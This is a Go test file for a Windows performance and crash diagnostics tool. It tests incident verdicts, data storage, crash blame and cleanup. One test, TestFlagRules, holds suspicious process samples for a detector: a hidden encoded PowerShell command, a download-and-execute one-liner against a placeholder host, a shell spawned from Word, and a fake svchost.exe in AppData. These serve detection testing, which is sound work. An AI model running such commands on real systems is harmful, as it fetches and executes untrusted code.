package app

import (
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"
	"time"

	"lookylook/internal/model"
)

func runSim(t *testing.T, secs int) *Hub {
	h, err := NewHub(t.TempDir(), true)
	if err != nil {
		t.Fatal(err)
	}
	s := NewSim(h)
	start := int64(1_760_000_400_000) // multiple of the cycle
	start -= (start / 1000 % simCycle) * 1000
	for i := 0; i < secs; i++ {
		h.Push(s.Tick(start + int64(i)*1000))
	}
	h.Close()
	return h
}

func TestVerdicts(t *testing.T) {
	h := runSim(t, simCycle+30)
	want := []struct{ kind, top, conf string }{
		{"stutter", "Microsoft Defender", "strong"},
		{"stutter", "NVIDIA graphics driver", "strong"},
		{"net", "Steam was downloading", "strong"},
		{"stutter", "Graphics memory was full", "likely"},
		{"stutter", "Nothing else was in the way", "guess"},
		{"net", "past your provider's first box", "strong"},
		{"freeze", "SSD stopped answering", "strong"},
		{"stutter", "Windows Update installer", "likely"},
		{"net", "between this PC and your router", "strong"},
		{"stutter", "Microsoft Defender", "strong"},
		{"stutter", "NVIDIA graphics driver", "strong"},
	}
	for _, in := range h.incs {
		fmt.Printf("%-8s %-28s %-32s %-7s %.2f %s\n", in.Kind, in.Title, in.What, in.Conf, in.Causes[0].Score, in.Causes[0].Text)
		for _, c := range in.Causes[1:] {
			fmt.Printf("%60s also %.2f %s\n", "", c.Score, c.Text)
		}
		if os.Getenv("V") != "" {
			fmt.Println("      ", strings.Join(in.Causes[0].Ev, " / "), "=>", in.Causes[0].Fix)
		}
	}
	if len(h.incs) != len(want) {
		t.Fatalf("got %d incidents, want %d", len(h.incs), len(want))
	}
	for i, w := range want {
		in := h.incs[i]
		if in.Kind != w.kind || !strings.Contains(in.Causes[0].Text, w.top) || in.Conf != w.conf {
			t.Errorf("%d: got %s/%s/%q want %+v", i, in.Kind, in.Conf, in.Causes[0].Text, w)
		}
	}
}

// Ten quiet minutes must stay quiet.
func TestNoFalseAlarms(t *testing.T) {
	h, _ := NewHub(t.TempDir(), true)
	defer h.Close() // Windows deletes no folder with an open file in it
	s := NewSim(h)
	for i := 0; i < 20000; i++ {
		h.Push(s.Tick(1_800_000_000_000/simCycle/1000*simCycle*1000 + int64(1800+100+i%140)*1000*0 + int64(i)*1000*0 + int64(100+i%140)*1000 + int64(i/140)*simCycle*1000))
	}
	if n := len(h.incs); n != 0 {
		t.Errorf("%d false alarms, first: %s / %s", n, h.incs[0].Title, h.incs[0].Causes[0].Text)
	}
}

func TestStoreRoundTrip(t *testing.T) {
	h := runSim(t, 1200)
	st := h.store
	last := st.Last()
	if last == nil {
		t.Fatal("no last tick")
	}
	for _, ms := range []int64{300_000, 900_000} { // from packed blocks, then straight from the files
		n := int64(0)
		st.each(last.T-ms, last.T, func(*model.Tick) { n++ })
		if n != ms/1000+1 {
			t.Errorf("%d seconds read back out of %d", n, ms/1000+1)
		}
	}
	if r := st.Roll(last.T-1200_000, last.T); len(r) < 19 {
		t.Errorf("roll %d", len(r))
	}
	h.ring = memory{}
	if at := h.At(last.T - 300_500); at == nil || at.T != last.T-301_000+0 && at.T != last.T-300_000 {
		t.Errorf("at %+v", at)
	}
	if sp := h.Span(last.T-60_000, last.T); sp == nil || len(sp.Apps) < 10 {
		t.Error("span")
	}
	fmt.Printf("disk use per day: %.1f MB compressed-ish\n", float64(st.Size())/1200*86400/1e6)
}

func TestFlagRules(t *testing.T) {
	f := NewFlagger()
	f.Started(ProcStart{Exe: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`, Signed: 1})
	f.Started(ProcStart{Exe: "explorer.exe", Path: `C:\Windows\explorer.exe`, Signed: 1})
	f.Started(ProcStart{Exe: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell -NoProfile -Command "Get-Date"`, Signed: 1})
	f.Started(ProcStart{Exe: "Discord.exe", Path: `C:\Users\g\AppData\Local\Discord\Discord.exe`, Signed: 1})
	if len(f.flags) != 0 {
		t.Fatalf("false flags: %d", len(f.flags))
	}
	bad := []ProcStart{
		{Exe: "svchost.exe", Path: `C:\Users\g\AppData\Roaming\svchost.exe`, Signed: 2},
		{Exe: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell -w hidden -enc ` + strings.Repeat("QWxh", 20), Signed: 1},
		{Exe: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell "iex (iwr https://x.test/a.ps1)"`, Signed: 1},
		{Exe: "cmd.exe", Path: `C:\Windows\System32\cmd.exe`, Cmd: `cmd /c whoami`, ParentExe: "WINWORD.EXE", Signed: 1},
		{Exe: "free.exe", Path: `C:\Users\g\Downloads\free.exe`, Signed: 2},
	}
	for i, b := range bad {
		f.Started(b)
		if len(f.flags) != i+1 {
			t.Errorf("%d not flagged once: have %d", i, len(f.flags))
		}
	}
}

// The PC dies mid-game while the graphics driver is misbehaving. On the next
// start the last recorded seconds have to explain it.
func TestHardCrash(t *testing.T) {
	dir := t.TempDir()
	h, _ := NewHub(dir, true)
	s := NewSim(h)
	start := int64(1_760_000_400_000)
	start -= (start / 1000 % simCycle) * 1000
	for i := 0; i <= 250; i++ { // ends on the driver scene
		h.Push(s.Tick(start + int64(i)*1000))
	}
	// no Close: the power went
	h2, _ := NewHub(dir, true)
	NewSim(h2)
	last := h2.store.Last()
	if last == nil || last.T != start+250_000 {
		t.Fatalf("lost the last second: %+v", last)
	}
	boot := last.T + 90_000
	restarts := func() (o []*model.Incident) {
		for _, i := range h2.incs {
			if i.Kind == "restart" {
				o = append(o, i)
			}
		}
		return
	}
	h2.CheckRestart(last, boot)
	if len(restarts()) != 0 {
		t.Fatal("blamed a crash without Windows saying so")
	}
	h2.AddEvent(&model.RawEvent{Prov: "Microsoft-Windows-Kernel-Power", ID: 41, Level: 1, T: boot + 9000})
	h2.CheckRestart(last, boot)
	h2.CheckRestart(last, boot)
	r := restarts()
	if len(r) != 1 || !strings.Contains(r[0].Causes[0].Text, "NVIDIA") {
		t.Fatalf("%+v", r)
	}
	fmt.Println(r[0].Title, "|", r[0].What, "|", r[0].Causes[0].Text)
}

func TestFolderStaysSmall(t *testing.T) {
	h := runSim(t, 1500)
	st := h.store
	files, _ := filepath.Glob(filepath.Join(st.dir, "raw", "*", "*"))
	if len(files) < 5 {
		t.Fatal(files)
	}
	sort.Strings(files)
	size, now := st.Size(), time.Now().UnixMilli()
	if n := st.Shrink(size/2, now); n != 0 {
		t.Error("took away seconds of the last two hours")
	}
	for _, f := range files[:len(files)-1] {
		os.Chtimes(f, time.Now(), time.Now().Add(-30*time.Hour))
	}
	os.WriteFile(filepath.Join(st.dir, "inc", "ffffffffffff.json"), []byte("[]"), 0o644)
	os.WriteFile(filepath.Join(st.dir, "tune.json.tmp"), []byte("{"), 0o644)
	os.WriteFile(filepath.Join(st.dir, "inc", "new.json"), []byte("[]"), 0o644)
	for _, f := range []string{"inc/ffffffffffff.json", "tune.json.tmp"} {
		os.Chtimes(filepath.Join(st.dir, f), time.Now(), time.Now().Add(-30*time.Hour))
	}
	incs, kept := len(h.incs), 0
	h.Sweep()
	left, _ := filepath.Glob(filepath.Join(st.dir, "inc", "*"))
	for _, f := range left {
		kept += model.B2i(filepath.Base(f) == "new.json")
		if strings.Contains(f, "ffffffffffff") {
			t.Error("a frame record of nothing stayed")
		}
	}
	if _, err := os.Stat(filepath.Join(st.dir, "tune.json.tmp")); err == nil || kept != 1 || len(h.incs) != incs {
		t.Error("swept the wrong things")
	}
	want := size * 3 / 4
	if n := st.Shrink(want, now); n == 0 || st.Size() > want {
		t.Errorf("%d files gone, %d left of %d", n, st.Size(), size)
	}
	if _, err := os.Stat(files[0]); err == nil {
		t.Error("the oldest is still there")
	}
	if _, err := os.Stat(files[len(files)-1]); err != nil {
		t.Error("the newest is gone")
	}
}

func TestNothingIsWrittenAfterClosing(t *testing.T) {
	dir := t.TempDir()
	st, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	at := blockOf(1_760_000_400_000)
	for i := int64(0); i < 4; i++ {
		for s := int64(0); s < 200; s++ {
			st.Add(&model.Tick{T: at + i*blockMs + s*1000})
		}
	}
	st.Close()
	open, _ := filepath.Glob(filepath.Join(dir, "raw", "*", "*.tmp"))
	plain, _ := filepath.Glob(filepath.Join(dir, "raw", "*", "*.jsonl"))
	if len(open) != 0 || len(plain) != 1 {
		t.Errorf("%d blocks half packed and %d unpacked, want 0 and only the last", len(open), len(plain))
	}
}
